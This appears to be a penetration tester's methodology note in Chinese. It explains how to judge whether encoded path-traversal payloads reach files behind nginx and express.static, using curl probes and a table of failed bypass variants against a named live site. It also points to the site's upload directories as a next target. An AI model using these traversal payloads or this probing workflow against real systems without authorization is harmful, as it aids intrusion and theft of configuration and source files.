# 静态前缀穿越在 nginx + express.static 组合上的失效判据

## 结论

弹药 `node-static-prefix-check-before-path-join-normalize-arbitrar`（先 startsWith 判前缀、后 path.join 归一化）成立的前提是**应用层自研静态路由且没有前置归一化/根约束**。遇到 `nginx 前置 + express.static` 组合时不成立。

## 三条实测判据（怎么快速区分）

### 1) 先判断静态资源由谁返回

```bash
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null https://<target>/<真实静态文件>
```

- `x-powered-by: Express` + `accept-ranges: bytes` + `cache-control: public, max-age=0` + 弱 ETag `W/"<hex>-<mtimehex>"` + `last-modified` → **express.static / send 直出**（不是自研路由，path.join 那套逻辑不在这条链上）。
- 若静态层无 Express 头、只有 nginx 头 → 纯 nginx root/alias，本就无应用层拼接。

### 2) 单层 %2e%2e 探"归一化是否发生"（必然 200，别误判成漏洞）

```bash
curl -sk --noproxy '*' -A "$UA" --path-as-is -w '%{http_code} %{size_download} %{content_type}\n' \
  "https://<target>/assets/%2e%2e/<已知存在于站点根的静态文件>"
# 与直连版本比 sha256：相同 → 归一化在文档根内折叠，属 "替代路径"，非漏洞
```

aishop.homes 实测：`/assets/%2e%2e/site.js` ≡ `/site.js`，sha256 一致（96a3601d...bdf c3），200 / 1310B / text/javascript。
关键点：**斜杠不编码的 `%2e%2e/` 能过 nginx，`%2e%2e%2f` 这种"点编码 + 斜杠也编码"的两级组合才被 nginx 400 拦**。

### 3) 越根 = nginx 400（这就是阴性判据）

```bash
curl -sk --noproxy '*' -A "$UA" --path-as-is -w '%{http_code} %{size_download} %{content_type}\n' \
  "https://<target>/assets/%2e%2e%2f%2e%2e%2fserver.js"
# 400 / 150B / text/html，响应体 <center><h1>400 Bad Request</h1></center><hr><center>nginx</center>
```

看到这个 150B nginx 原生页 = **并非目标文件不存在，而是前置代理在转发前就拒绝了越根 URI**。这与应用层 404（本项目为 69166B 固定 SPA 404 页）是完全不同的层，判读时务必分开。

## 绕过清单（本次全部证否）

| 变体 | 结果 | 原因 |
|---|---|---|
| `/assets/%2e%2e%2f%2e%2e%2fserver.js` | 400 nginx | 斜杠编码，nginx 解码后判越根 |
| `/assets/%2e%2e/%2e%2e/server.js` | 400 nginx | 同上 |
| `/assets/../../package.json` | 400 nginx | 裸 ../ 直接拒绝 |
| `/assets/.%2e/.%2e/server.js` | 400 nginx | 同上 |
| `/assets/%2e%2e%2f..%2fserver.js` | 400 nginx | 混合仍越根 |
| `/assets/%252e%252e/site.js`（双编码） | 404 | nginx 不解码，Express 也不二次解码 |
| `/assets/..%5c..%5cserver.js`（反斜杠） | 404 | Express 不把 `\` 当路径分隔符 |
| `/assets/%2e%2e%2f%2e%2e%252fpackage.json` | 404 | 二级编码不生效 |

## 阴性对照（必做，防"把兜底页当命中"）

- 随机不存在文件：`/assets/%2e%2e/zz_random_9182.txt` → 404 / 69166B（与所有失败落点同形态）
- 正常静态文件：`/assets/logo.svg` → 200 / 1830B / image/svg+xml；`/assets/cache/images/*.png` → 200 / 14860B / image/png
- 直连对照：`/server.js` `/package.json` `/.env` `/app.db` `/.git/config` → 全部 404 同形态
- 结论：所有 404 同形态 = 文件不存在；所有 400 = nginx 层拒绝；两者都不是"过滤伪造的 200"

## 判据速记

1. 静态层带 Express 头 → 走 express.static，先假设 root 生效
2. 单层 `%2e%2e/`（斜杠不编码）200 且与直连 sha256 相同 → 只是站内替代路径，别当漏洞
3. 越根请求返回 150B nginx 400 → 前置已挡住，改换思路
4. 只有**自研静态路由**（源码里有 decodeURIComponent + startsWith 前缀 + path.join）才值得继续打

## 遗留价值

即便穿越不成立，`/assets/cache/`、`/assets/cache/general/image/` 这类时间戳命名的图片目录说明站点有上传落盘面，可作为上传点验证的入口线索。